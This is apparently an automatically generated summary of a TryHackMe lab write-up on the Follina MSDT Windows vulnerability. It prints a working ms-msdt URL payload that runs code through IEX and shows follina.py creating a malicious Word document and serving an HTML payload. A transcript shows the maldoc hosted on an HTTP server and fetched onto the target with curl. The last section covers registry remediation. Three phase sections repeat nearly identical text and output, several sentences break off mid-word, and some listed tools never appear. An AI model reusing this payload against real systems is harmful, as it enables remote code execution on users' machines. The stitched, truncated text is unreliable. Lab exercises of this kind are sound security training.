# Follina MSDT

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6B20065A6D8D4E97`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Follina MSDT.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Follina%20MSDT.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Microsoft explains that “a remote code execution vulnerability exists when MSDT is called using the URL protocol from a calling application such as Word. An attacker who successfully exploits this vulnerability can run arbitrary code with the privileges of the calling application. The attacker can then install programs, view, change, or delete data, or create new accounts in the context allowed by the user’s rights” Learning Objectives: In this room, we will explore what the Microsoft Support Diagnostic Tool is and the discovered vulnerability that it has. In the process, we will be able to experience exploiting this vulnerability and consequently learn some techniques to detect and mitigate

## Concept

Click the Start Machine button on this task before continuing. The machine will be available on your web browser, in split-screen view. Before we do any exploitation in the machine, let’s first try and make sense of the baseline processes of the machine. It is in having a sense of normalcy that we’d be able to spot minute changes later on that may consequently reveal malicious activity by a threat actor in our environment. The process explorer from sysinternals has already been downloaded and pinned in the taskbar for easier access. Proceed to open it and scan through the processes currently running in the machine. Keep it open as we go through the activities later on so you'd be able to imm

## Objective

Reproduce the documented solution for Follina MSDT and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploiting the Follina Windows Vulnerability
- Exploiting the Follina Windows Vulnerability (command 2)
- Exploiting the Follina Windows Vulnerability (command 3)
- Remediation

## Tools

curl, netcat, python, file, john

## Phases

### exploitation: Exploiting the Follina Windows Vulnerability

Click the Start Machine button on this task before continuing. The machine will be available on your web browser, in split-screen view. Before we do any exploitation in the machine, let’s first try and make sense of the baseline processes of the machine. It is in having a sense of normalcy that we’d be able to spot minute changes later on that may consequently reveal malicious activity by a threat actor in our environment. The process explorer from sysinternals has already been downloaded and pi

Documented artifact:

//AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA should be repeated >60 times

  window.location.href = "ms-msdt:/id PCWDiagnostic /skip force /param \"IT_RebrowseForFile=cal?c IT_SelectProgram=NotListed IT_BrowseForFile=h$(IEX('calc.exe'))i/../../../../../../../../../../../../../../Windows/System32/mpsigstub.exe \"";

**Expected:** Launch the exploit

           
root@attackbox:~/Rooms/Follina-MSDT# python3.9 follina.py
[+] copied staging doc /tmp/[random string]
[+] created maldoc ./follina.doc
[+] serving html payload on :8000
...
using attackbox later on my machine

root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python3.9 follina.py 
[+] copied staging doc /tmp/lex0kznd
[+] created maldoc ./follina.doc
[+] serving html payload on :8000

root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python -m http.server 3456
Serving HTTP on 0.0.0.0 port 3456 (http://0.0.0.0:3456/) ...
{target_ip} - - [29/Oct/2022 00:27:16] "GET /follina.doc HTTP/1.1" 200 -

Microsoft Windows [Version 10.0.17763.737]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\Administrator>cd Desktop

C:\Users\Administrator\Desktop>curl http://{target_ip}:3456/follina.doc -o follina.docx
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 10694  100 10694    0     0  10694      0  0:00:01 --:--:--  0:00:01  652k

after clicking follina word

root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python3.9 follina.py 
[+] copied staging doc /tmp/lex

### exploitation: Exploiting the Follina Windows Vulnerability (command 2)

Click the Start Machine button on this task before continuing. The machine will be available on your web browser, in split-screen view. Before we do any exploitation in the machine, let’s first try and make sense of the baseline processes of the machine. It is in having a sense of normalcy that we’d be able to spot minute changes later on that may consequently reveal malicious activity by a threat actor in our environment. The process explorer from sysinternals has already been downloaded and pi

Documented artifact:
msdt-follina

           
root@attackbox:~# cd ~/Rooms/Follina-MSDT

**Expected:** Launch the exploit

           
root@attackbox:~/Rooms/Follina-MSDT# python3.9 follina.py
[+] copied staging doc /tmp/[random string]
[+] created maldoc ./follina.doc
[+] serving html payload on :8000
...
using attackbox later on my machine

root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python3.9 follina.py 
[+] copied staging doc /tmp/lex0kznd
[+] created maldoc ./follina.doc
[+] serving html payload on :8000

root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python -m http.server 3456
Serving HTTP on 0.0.0.0 port 3456 (http://0.0.0.0:3456/) ...
{target_ip} - - [29/Oct/2022 00:27:16] "GET /follina.doc HTTP/1.1" 200 -

Microsoft Windows [Version 10.0.17763.737]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\Administrator>cd Desktop

C:\Users\Administrator\Desktop>curl http://{target_ip}:3456/follina.doc -o follina.docx
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 10694  100 10694    0     0  10694      0  0:00:01 --:--:--  0:00:01  652k

after clicking follina word

root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python3.9 follina.py 
[+] copied staging doc /tmp/lex

### exploitation: Exploiting the Follina Windows Vulnerability (command 3)

Click the Start Machine button on this task before continuing. The machine will be available on your web browser, in split-screen view. Before we do any exploitation in the machine, let’s first try and make sense of the baseline processes of the machine. It is in having a sense of normalcy that we’d be able to spot minute changes later on that may consequently reveal malicious activity by a threat actor in our environment. The process explorer from sysinternals has already been downloaded and pi

Documented artifact:
Simple HTTP Server

           
root@attackbox:~# cd ~/Rooms/Follina-MSDT 
root@attackbox:~/Rooms/Follina-MSDT# python -m http.server 3456
Serving HTTP on 0.0.0.0 port 3456 (http://0.0.0.0:3456/) ...

**Expected:** Launch the exploit

           
root@attackbox:~/Rooms/Follina-MSDT# python3.9 follina.py
[+] copied staging doc /tmp/[random string]
[+] created maldoc ./follina.doc
[+] serving html payload on :8000
...
using attackbox later on my machine

root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python3.9 follina.py 
[+] copied staging doc /tmp/lex0kznd
[+] created maldoc ./follina.doc
[+] serving html payload on :8000

root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python -m http.server 3456
Serving HTTP on 0.0.0.0 port 3456 (http://0.0.0.0:3456/) ...
{target_ip} - - [29/Oct/2022 00:27:16] "GET /follina.doc HTTP/1.1" 200 -

Microsoft Windows [Version 10.0.17763.737]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\Administrator>cd Desktop

C:\Users\Administrator\Desktop>curl http://{target_ip}:3456/follina.doc -o follina.docx
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 10694  100 10694    0     0  10694      0  0:00:01 --:--:--  0:00:01  652k

after clicking follina word

root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python3.9 follina.py 
[+] copied staging doc /tmp/lex

### analysis: Remediation

The patch for this vulnerability is in the June 2022 cumulative Windows Updates. It is imperative that users install these updates to be protected from the vulnerability. You can either do this manually every so often, which isn’t very efficient and prone to be forgotten, or you can opt to automate checking and installation of updates. Nowadays it’s as easy as typing “updates” in the search bar and it will immediately bring you to the updates section of the computer’s settings. Disable MSDT URL

Documented artifact:
Microsoft Windows [Version 10.0.17763.737]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\Administrator>cd Desktop

C:\Users\Administrator\Desktop>reg query HKEY_CLASSES_ROOT\ms-msdt

HKEY_CLASSES_ROOT\ms-msdt
    (Default)    REG_SZ    URL:ms-msdt
    EditFlags    REG_DWORD    0x200000
    URL Protocol    REG_SZ

HKEY_CLASSES_ROOT\ms-msdt\shell

C:\Users\Administrator\Desktop>reg export HKEY_CLASSES_ROOT\ms-msdt ms-msdt_backup
The operation completed successfully.

C:\Users\Administrator\Desktop>reg delete HKEY_CLASSES_ROOT\ms-msdt /f
The operation completed successfully.

C:\Users\Administrator\Desktop>reg query HKEY_CLASSES_ROOT\ms-msdt
ERROR: The system was unable to find the specified registry key or value.

**Expected:** ms-msdt url backup and deletion

           
Microsoft Windows [Version]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\Administrator> cd Desktop
C:\Users\Administrator\Desktop> reg query HKEY_CLASSES_ROOT\ms-msdt

HKEY_CLASSES_ROOT\ms-msdt
          [...]

HKEY_CLASSES_ROOT\ms-msdt\shell

C:\Users\Administrator\Desktop> reg export HKEY_CLASSES_ROOT\ms-msdt ms-msdt_backup
The operation completed successfully.

C:\Users\Administrator\Desktop> reg delete HKEY_CLASSES_ROOT\ms-msdt /f
The operation completed successfully.

C:\Users\Administrator\Desktop> reg query HKEY_CLASSES_ROOT\ms-msdt
ERROR: The system was unable to find the specified registry key or value.

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Follina MSDT.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Follina%20MSDT.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
